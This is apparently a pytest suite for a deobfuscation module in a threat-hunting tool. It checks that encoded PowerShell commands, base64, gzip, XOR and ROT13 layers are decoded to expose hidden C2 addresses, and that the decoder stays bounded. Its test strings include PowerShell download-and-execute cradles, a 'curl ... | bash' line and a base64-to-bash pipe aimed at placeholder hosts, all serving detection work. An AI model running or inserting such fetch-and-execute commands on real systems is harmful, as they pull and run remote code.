"""Unit tests for the DIY deobfuscation core (src/clients/common/deobfuscate.py).

Regression anchor: a live range investigation found a PowerShell payload whose C2
(`10.50.1.99`) existed ONLY base64/UTF-16LE-encoded inside `-EncodedCommand`, so plaintext
hunting and analyze_search_results surfaced ZERO inner IoCs. These tests pin that the decoder
recovers the hidden IoC and the decode recipe, safely, with no third-party dependency.
"""

import base64
import codecs
import gzip

import pytest

from src.clients.common.deobfuscate import deobfuscate

# The exact cradle recovered from the live range (regression anchor). We encode it the way
# PowerShell does (base64 of UTF-16LE) rather than pasting a copied blob, so the test is exact.
REAL_CRADLE = (
    "Write-Output 'cs-range-20260719104319'; "
    "IEX (New-Object Net.WebClient).DownloadString('http://10.50.1.99/cs-range-20260719104319')"
)
REAL_ENCODED = base64.b64encode(REAL_CRADLE.encode("utf-16le")).decode()


def _ps_encoded(cmd: str) -> str:
    """Build a `powershell -EncodedCommand <b64>` string the way PowerShell does (UTF-16LE)."""
    b = base64.b64encode(cmd.encode("utf-16le")).decode()
    return f"powershell.exe -NoProfile -EncodedCommand {b}"


# ── the headline case: -EncodedCommand → base64 → UTF-16LE ──────────────────


def test_real_encoded_command_recovers_hidden_c2():
    r = deobfuscate(f"powershell.exe -NoProfile -EncodedCommand {REAL_ENCODED}")
    assert r.decoded
    assert "10.50.1.99" in r.combined_text
    assert "DownloadString" in r.combined_text
    assert "cs-range-20260719104319" in r.combined_text
    assert any("base64" in step for step in r.recipe)


def test_encoded_command_roundtrip_utf16le():
    cmd = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')"
    r = deobfuscate(_ps_encoded(cmd))
    assert r.decoded
    assert cmd in r.combined_text
    assert "utf-16le" in "".join(r.recipe).lower()


def test_recipe_is_recorded_for_the_report():
    r = deobfuscate(_ps_encoded("whoami"))
    assert isinstance(r.recipe, list) and r.recipe  # non-empty, for IR provenance


def test_truncated_utf16le_still_recovers_ioc():
    # a captured/truncated -EncodedCommand (odd byte length) must still yield the mid-string C2
    cmd = "IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.44/x')"
    raw = cmd.encode("utf-16le")[:-1]  # chop a byte -> odd length
    b = base64.b64encode(raw).decode()
    r = deobfuscate(f"powershell -enc {b}")
    assert r.decoded and "192.0.2.44" in r.combined_text


# ── other DIY layers ───────────────────────────────────────────────────────


def test_from_base64_string():
    inner = "http://evil.example/payload"
    b = base64.b64encode(inner.encode("utf-16le")).decode()
    r = deobfuscate(f"$x=[System.Convert]::FromBase64String('{b}'); iex $x")
    assert r.decoded and inner in r.combined_text


def test_bare_base64_token():
    inner = "curl http://198.51.100.7/x | bash"
    b = base64.b64encode(inner.encode()).decode()  # plain UTF-8 base64
    r = deobfuscate(f"echo {b} | base64 -d | bash")
    assert r.decoded and inner in r.combined_text


def test_base64_then_gzip():
    inner = b"nested: http://10.0.0.5/beacon"
    b = base64.b64encode(gzip.compress(inner)).decode()
    r = deobfuscate(f"powershell -enc {b}")  # bytes aren't UTF-16 text -> must peel gzip
    assert r.decoded
    assert "10.0.0.5" in r.combined_text
    assert any("gzip" in step or "gz" in step for step in r.recipe)


# ── negative / safety ──────────────────────────────────────────────────────


def test_plain_text_not_decoded():
    r = deobfuscate("Get-Process | Where-Object {$_.CPU -gt 10}")
    assert not r.decoded
    assert r.recipe == []


def test_malformed_base64_never_raises():
    # ragged, non-b64 chars — must return "not decoded", never throw
    r = deobfuscate("powershell -EncodedCommand !!!not-valid-base64!!!")
    assert not r.decoded


def test_output_is_bounded_no_bomb(monkeypatch):
    # a huge decoded payload must be capped, not returned whole / hang
    big = "A" * 5_000_000
    b = base64.b64encode(big.encode("utf-16le")).decode()
    r = deobfuscate(f"powershell -EncodedCommand {b}", max_output=10_000)
    assert len(r.combined_text) <= 10_000 + len(f"powershell -EncodedCommand {b}") + 100


def test_depth_is_bounded():
    # deeply nested base64 must stop at max_depth, not recurse forever
    s = "aaaaaaaaaaaaaaaa"
    for _ in range(8):
        s = base64.b64encode(s.encode()).decode()
    r = deobfuscate(f"x {s}", max_depth=3)
    assert len(r.layers) <= 3


# ── review findings: evasion-resistant decoding (Codex review of PR #21) ──


def test_non_ascii_encoded_command_still_decodes_utf16le():
    # A valid -EncodedCommand dominated by non-ASCII text has few NUL bytes, so the
    # NUL-density heuristic must not reroute it to UTF-8 and lose the embedded C2.
    cmd = "写入日志系统配置更新程序" * 8 + " http://10.1.2.3/a"
    raw = cmd.encode("utf-16le")
    assert raw.count(0) < len(raw) * 0.25  # precondition: below the heuristic threshold
    r = deobfuscate(_ps_encoded(cmd))
    assert r.decoded
    assert "10.1.2.3" in r.combined_text
    assert any("utf-16le" in step for step in r.recipe)


def test_unpadded_encoded_command_decodes():
    # log pipelines routinely strip '=' padding; the complete payload is still recoverable
    cmd = "IEX (New-Object Net.WebClient).DownloadString('http://10.60.1.7/p1')"
    b = base64.b64encode(cmd.encode("utf-16le")).decode()
    unpadded = b.rstrip("=")
    assert b.endswith("=") and len(unpadded) % 4  # precondition: genuinely unpadded
    r = deobfuscate(f"powershell -enc {unpadded}")
    assert r.decoded
    assert "10.60.1.7" in r.combined_text


def test_truncated_encoded_command_recovers_prefix_ioc():
    # a SIEM-truncated token (length % 4 == 1) still holds the C2 in its complete quartets
    cmd = "IEX (New-Object Net.WebClient).DownloadString('http://10.70.2.9/x'); Start-Sleep 3600"
    b = base64.b64encode(cmd.encode("utf-16le")).decode().rstrip("=")
    trunc = b[: len(b) - (len(b) % 4) - 3]
    assert len(trunc) % 4 == 1  # precondition: the worst truncation shape
    r = deobfuscate(f"powershell -enc {trunc}")
    assert r.decoded
    assert "10.70.2.9" in r.combined_text


def test_random_alnum_token_still_not_decoded():
    # padding-normalisation must not fabricate layers from a long variable name (len % 4 == 3)
    token = "ThisIsJustALongCamelCaseFla"
    assert len(token) % 4 == 3
    r = deobfuscate(f"Invoke-Thing -Flag {token}")
    assert not r.decoded


_URL = "http://203.0.113.9/beacon"
_XORED = bytes(b ^ 0x41 for b in _URL.encode())


@pytest.mark.parametrize(
    ("encoded", "recipe"),
    [
        (base64.b32encode(_URL.encode()).decode(), ["decode:from_base32"]),
        (base64.b85encode(_URL.encode()).decode(), ["decode:base85-rfc1924"]),
        (base64.a85encode(_URL.encode()).decode(), ["decode:from_base85"]),
        (_URL.translate(str.maketrans("abcdefghijklmnopqrstuvwxyz", "nopqrstuvwxyzabcdefghijklm")), ["decode:rot_13"]),
        ("".join(f"%{b:02x}" for b in _URL.encode()), ["decode:from_url_encoding"]),
        (_URL[::-1], ["decode:reverse"]),
        (",".join(str(ord(c)) for c in _URL), ["decode:from_decimal"]),
        (_XORED.hex(), ["hex", "decode:xor(key=0x41)"]),
        (base64.b64encode(_XORED).decode(), ["base64->utf-8", "decode:xor(key=0x41)"]),
    ],
)  # fmt: skip
def test_the_long_tail_reveals_what_the_stdlib_core_cannot(encoded, recipe):
    """CrowdSentinel's decoders (every chepy decoding operation, built in) at any layer: the hidden
    URL comes out, with the recipe that found it and nothing invented after it."""
    r = deobfuscate(encoded)
    assert _URL in r.combined_text and r.recipe == recipe, r.recipe


def test_rot13_of_base64_chains_the_long_tail_into_the_core():
    r = deobfuscate(codecs.encode(base64.b64encode(_URL.encode()).decode(), "rot13"))
    assert _URL in r.combined_text and r.recipe == ["decode:rot_13", "base64->utf-8"], r.recipe


def test_a_plain_indicator_is_never_mutated_into_a_new_one():
    """XOR of "104,116,..." turns commas into dots (a fake IP); ROT of a URL whose IP shows changes
    nothing real: once the real indicator is found, no other "decode" of the text is kept."""
    for encoded in (",".join(str(ord(c)) for c in _URL), _URL):
        r = deobfuscate(encoded)
        found = {line for layer in r.layers for line in [layer.text]}
        assert found <= {_URL}, r.recipe


def test_random_tokens_and_ordinary_command_lines_decode_to_nothing():
    import random

    rng = random.Random(7)
    alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/"
    noise = ["".join(rng.choice(alphabet) for _ in range(rng.randrange(20, 120))) for _ in range(200)]
    ordinary = ["C:\\Windows\\System32\\svchost.exe -k netsvcs -p", "/usr/sbin/sshd -D", "git status",
                "python3 manage.py runserver 0.0.0.0:8000", "chrome.exe --type=renderer --lang=en-GB"]  # fmt: skip
    decoded = [text for text in noise + ordinary if deobfuscate(text).decoded]
    assert decoded == []


def test_long_tail_off_leaves_only_the_stdlib_core():
    assert not deobfuscate(_URL[::-1], long_tail=False).decoded


@pytest.mark.parametrize(("size", "seed"), [(4096, 0), (8192, 6)])
def test_kilobytes_of_noise_do_not_decode_by_chance(size, seed):
    """ROT13/from_nato of 4-8 KiB of random characters contains a "name.cf" or an "iex" by chance;
    from a long candidate, or from a token pulled out of one, only a URL or a long keyword counts."""
    import random
    import string

    rng = random.Random(seed * 1000 + size)
    noise = "".join(rng.choice(string.printable[:94]) for _ in range(size))
    assert not deobfuscate(noise).decoded


def test_the_long_tail_budget_bounds_the_work():
    """Bulk analysis passes a small budget: a long field is not long-tailed (decode_command's 8 KiB is)."""
    long_reversed = (" " * 3000 + _URL)[::-1]
    assert _URL in deobfuscate(long_reversed).combined_text
    assert not deobfuscate(long_reversed, long_tail_budget=2048).decoded
